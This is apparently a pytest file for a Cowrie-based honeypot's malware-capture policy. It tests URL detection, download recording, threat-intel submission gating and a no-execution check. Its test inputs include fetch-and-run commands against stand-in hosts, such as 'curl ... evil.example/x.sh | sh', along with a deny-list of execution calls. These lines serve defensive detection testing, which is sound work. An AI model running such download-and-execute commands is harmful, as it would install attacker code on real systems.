# SPDX-License-Identifier: BSD-3-Clause
# SPDX-FileCopyrightText: 2026 Steve Osoro
"""
CLAUDE.md §30 items 17 (P5 URL detection), 18 (SHA256 computation on
fixture file), 19 (P5 no-execution enforcement).

Additional Phase 6 coverage: TI status (disabled / pending /
rate_limited) and observer plugin integration via the engine.
"""

from __future__ import annotations

import hashlib
import textwrap
from pathlib import Path

from policy_engine.decisions import (
    LogOnlyDecision,
    RecordArtifactDecision,
)
from policy_engine.logger import configure_fallback_paths

from tests.conftest import build_live_engine


def _engine(
    tmp_var: Path,
    *,
    ti_enabled: bool = False,
    max_ti_per_day: int = 50,
    yaml_path: Path | None = None,
):
    configure_fallback_paths(
        tmp_var / "log" / "policy_decisions.log",
        tmp_var / "log" / "policy_errors.log",
    )
    overrides = {
        "policy_p5_malware_capture": {
            "enabled": "true",
            "use_native_cowrie_capture": "true",
            "sandbox_refetch_enabled": "false",
            "threat_intel_submission_enabled": "true" if ti_enabled else "false",
            "max_submissions_per_day": str(max_ti_per_day),
        }
    }
    return build_live_engine(tmp_var, policy_overrides=overrides, yaml_path=yaml_path)


def _ack_yaml(tmp_path: Path) -> Path:
    """A YAML side-file that acknowledges third-party submission so the
    loader accepts threat_intel_submission_enabled=true."""
    p = tmp_path / "policy_engine.yaml"
    p.write_text(
        textwrap.dedent(
            """\
            data_handling:
              allow_third_party_submission: true
            """
        ),
        encoding="utf-8",
    )
    return p


def _seed_session(engine, transport_id: str = "t1", src_ip: str = "203.0.113.7"):
    ctx = engine.get_or_create_context(transport_id, src_ip, 33333)
    ctx.hassh = "h" * 32
    engine.on_auth(transport=None, username="root", success=True, src_ip=src_ip)
    return ctx


# ---- URL detection ----------------------------------------------------


def test_wget_with_http_url_detected(tmp_var: Path) -> None:
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    decisions = engine.on_command(_proto(ctx), "wget http://1.2.3.4/payload.sh")
    artifacts = [d for d in decisions if isinstance(d, RecordArtifactDecision)]
    assert len(artifacts) == 1
    assert artifacts[0].kind == "malware_url_attempt"
    assert "http://1.2.3.4/payload.sh" in artifacts[0].payload["urls"]


def test_curl_pipe_to_sh_detected(tmp_var: Path) -> None:
    """A canonical drive-by pipeline: `curl URL | sh`."""
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    decisions = engine.on_command(
        _proto(ctx), "curl -fsSL https://evil.example/x.sh | sh"
    )
    artifacts = [d for d in decisions if isinstance(d, RecordArtifactDecision)]
    assert any(a.kind == "malware_url_attempt" for a in artifacts)
    assert "https://evil.example/x.sh" in artifacts[0].payload["urls"]


def test_quoted_url_detected(tmp_var: Path) -> None:
    """`wget "URL"` form, URL inside double quotes."""
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    decisions = engine.on_command(
        _proto(ctx), 'wget "http://malicious.example/binary"'
    )
    artifacts = [d for d in decisions if isinstance(d, RecordArtifactDecision)]
    assert any(
        "http://malicious.example/binary" in a.payload["urls"] for a in artifacts
    )


def test_tftp_get_detected(tmp_var: Path) -> None:
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    decisions = engine.on_command(_proto(ctx), "tftp -g -r mal 198.51.100.5")
    # tftp triggers detection even without an http:// URL — we log the
    # command attempt with no extracted urls.
    assert any(isinstance(d, (LogOnlyDecision, RecordArtifactDecision)) for d in decisions)


def test_innocent_cat_not_detected(tmp_var: Path) -> None:
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    # "wget" appears as a substring in the path but isn't the command.
    decisions = engine.on_command(_proto(ctx), "cat /var/log/wget.log")
    artifacts = [d for d in decisions if isinstance(d, RecordArtifactDecision)]
    assert artifacts == []


def test_multiple_urls_in_one_line(tmp_var: Path) -> None:
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    line = (
        "wget http://a.example/x && wget http://b.example/y; "
        "curl http://c.example/z"
    )
    decisions = engine.on_command(_proto(ctx), line)
    artifacts = [d for d in decisions if isinstance(d, RecordArtifactDecision)]
    urls = sum([a.payload["urls"] for a in artifacts], [])
    assert "http://a.example/x" in urls
    assert "http://b.example/y" in urls
    assert "http://c.example/z" in urls


# ---- File download event handling -------------------------------------


def test_file_download_success_persisted(tmp_var: Path) -> None:
    """A successful cowrie.session.file_download event records a
    malware_captures row with the supplied SHA256."""
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    event = {
        "eventid": "cowrie.session.file_download",
        "session": ctx.transport_id,
        "src_ip": ctx.src_ip,
        "url": "http://1.2.3.4/payload.sh",
        "outfile": "/var/lib/cowrie/downloads/abc123",
        "shasum": "abc" * 21 + "a",  # 64 hex-ish chars
        "size": 4096,
        "command": "wget http://1.2.3.4/payload.sh",
    }
    engine.on_file_download(event)
    rows = engine.storage.get_malware_captures_for_src_ip(ctx.src_ip)
    assert len(rows) == 1
    row = rows[0]
    assert row["url"] == "http://1.2.3.4/payload.sh"
    assert row["shasum"] == event["shasum"]
    assert row["size"] == 4096
    assert row["status"] == "success"
    assert row["capture_method"] == "cowrie_native"
    assert row["ti_submission_status"] == "disabled"


def test_file_download_failed_persisted(tmp_var: Path) -> None:
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    event = {
        "eventid": "cowrie.session.file_download.failed",
        "session": ctx.transport_id,
        "src_ip": ctx.src_ip,
        "url": "http://offline.example/payload",
        "error": "Connection refused",
    }
    engine.on_file_download(event)
    rows = engine.storage.get_malware_captures_for_src_ip(ctx.src_ip)
    assert len(rows) == 1
    assert rows[0]["status"] == "failed"
    assert rows[0]["error_message"] == "Connection refused"


def test_sha256_from_fixture_file(tmp_var: Path, tmp_path: Path) -> None:
    """CLAUDE.md §30 #18 + §21 #3: SHA256 round-trips byte-exact.

    We compute the SHA256 of a fixture file ourselves and verify that
    P5 stores exactly what's passed in (it never recomputes — Cowrie's
    Artifact already did that)."""
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)

    fixture = tmp_path / "fixture.bin"
    payload = b"the quick brown fox jumps over the lazy dog\n" * 16
    fixture.write_bytes(payload)
    expected = hashlib.sha256(payload).hexdigest()

    event = {
        "eventid": "cowrie.session.file_download",
        "session": ctx.transport_id,
        "src_ip": ctx.src_ip,
        "url": "http://x.example/blob",
        "outfile": str(fixture),
        "shasum": expected,
        "size": len(payload),
    }
    engine.on_file_download(event)
    rows = engine.storage.get_malware_captures_for_src_ip(ctx.src_ip)
    assert rows[0]["shasum"] == expected
    # Re-read the fixture from disk to verify it hasn't been altered.
    assert hashlib.sha256(fixture.read_bytes()).hexdigest() == expected


# ---- TI submission gating ---------------------------------------------


def test_ti_disabled_by_default(tmp_var: Path) -> None:
    engine = _engine(tmp_var)
    ctx = _seed_session(engine)
    event = _basic_event(ctx, shasum="a" * 64, size=10)
    engine.on_file_download(event)
    rows = engine.storage.get_malware_captures_for_src_ip(ctx.src_ip)
    assert rows[0]["ti_submission_status"] == "disabled"


def test_ti_pending_when_enabled(tmp_var: Path, tmp_path: Path) -> None:
    engine = _engine(
        tmp_var, ti_enabled=True, max_ti_per_day=10, yaml_path=_ack_yaml(tmp_path)
    )
    ctx = _seed_session(engine)
    event = _basic_event(ctx, shasum="a" * 64, size=10)
    engine.on_file_download(event)
    rows = engine.storage.get_malware_captures_for_src_ip(ctx.src_ip)
    assert rows[0]["ti_submission_status"] == "pending"


def test_ti_rate_limited_above_threshold(tmp_var: Path, tmp_path: Path) -> None:
    """When the daily quota is exhausted, further captures get
    ti_submission_status='rate_limited' instead of 'pending'."""
    engine = _engine(
        tmp_var, ti_enabled=True, max_ti_per_day=2, yaml_path=_ack_yaml(tmp_path)
    )
    ctx = _seed_session(engine)
    for i in range(3):
        event = _basic_event(ctx, shasum=f"{i:064d}", size=10 + i)
        engine.on_file_download(event)
    rows = engine.storage.get_malware_captures_for_src_ip(ctx.src_ip)
    statuses = [r["ti_submission_status"] for r in rows]
    # First two captures: pending. Third hits the cap → rate_limited.
    assert statuses.count("pending") >= 2
    assert "rate_limited" in statuses


def test_ti_enabled_without_yaml_ack_rejected_at_load(tmp_var: Path) -> None:
    """CLAUDE.md §5 #12 + loader invariant: enabling TI without the
    YAML allow_third_party_submission flag must fail at config load."""
    from policy_engine.loader import ConfigError

    import pytest

    with pytest.raises(ConfigError):
        _engine(tmp_var, ti_enabled=True)


# ---- No-execution invariant -------------------------------------------


def test_no_subprocess_or_exec_in_module() -> None:
    """CLAUDE.md §21 must-not + §30 #19: P5 must never execute
    captured payloads. Grep the module source for subprocess/exec
    surface — this is a static defence-in-depth test."""
    import importlib.util

    spec = importlib.util.find_spec("policy_engine.policies.p5_malware_capture")
    assert spec is not None and spec.origin is not None
    source = Path(spec.origin).read_text(encoding="utf-8")
    forbidden = (
        "subprocess.",
        "os.system",
        "os.exec",
        "os.spawn",
        "Popen",
        "exec(",
        "eval(",
    )
    for needle in forbidden:
        assert needle not in source, f"P5 source contains forbidden token: {needle}"


# ---- Observer plugin shape ----------------------------------------------


def test_observer_plugin_forwards_file_download_only() -> None:
    """The cowrie_plugins observer plugin filters strictly to file_download
    eventids. Other events must not call the engine."""
    plugin_path = (
        Path(__file__).resolve().parent.parent
        / "cowrie_plugins"
        / "cowrie"
        / "output"
        / "policy_engine_observer.py"
    )
    source = plugin_path.read_text(encoding="utf-8")
    assert "cowrie.session.file_download" in source
    assert "on_file_download" in source
    # No bytes-handling code in the plugin (CLAUDE.md §21: native capture only).
    assert "subprocess" not in source
    assert "open(" not in source


# ---- helpers --------------------------------------------------------


def _basic_event(ctx, *, shasum: str, size: int) -> dict:
    return {
        "eventid": "cowrie.session.file_download",
        "session": ctx.transport_id,
        "src_ip": ctx.src_ip,
        "url": "http://example/test",
        "outfile": "/tmp/x",
        "shasum": shasum,
        "size": size,
    }


class _FakeFS:
    def __init__(self) -> None:
        self.dirs: dict[str, dict] = {}

    def exists(self, path: str) -> bool:
        return path in self.dirs

    def mkdir(self, path, *a, **k):  # noqa: ARG002
        self.dirs[path] = {}


class _FakeAvatar:
    home = "/root"
    uid = 0
    gid = 0


class _FakeInner:
    def __init__(self, tid: str) -> None:
        self.transportId = tid


class _FakeSess:
    def __init__(self, tid: str) -> None:
        self.conn = type("C", (), {"transport": _FakeInner(tid)})


class _FakeTT:
    def __init__(self, tid: str) -> None:
        self.session = _FakeSess(tid)


class _FakeTerm:
    def __init__(self, tid: str) -> None:
        self.transport = _FakeTT(tid)


def _proto(ctx):
    return type(
        "P",
        (),
        {
            "terminal": _FakeTerm(ctx.transport_id),
            "fs": _FakeFS(),
            "user": _FakeAvatar(),
        },
    )()
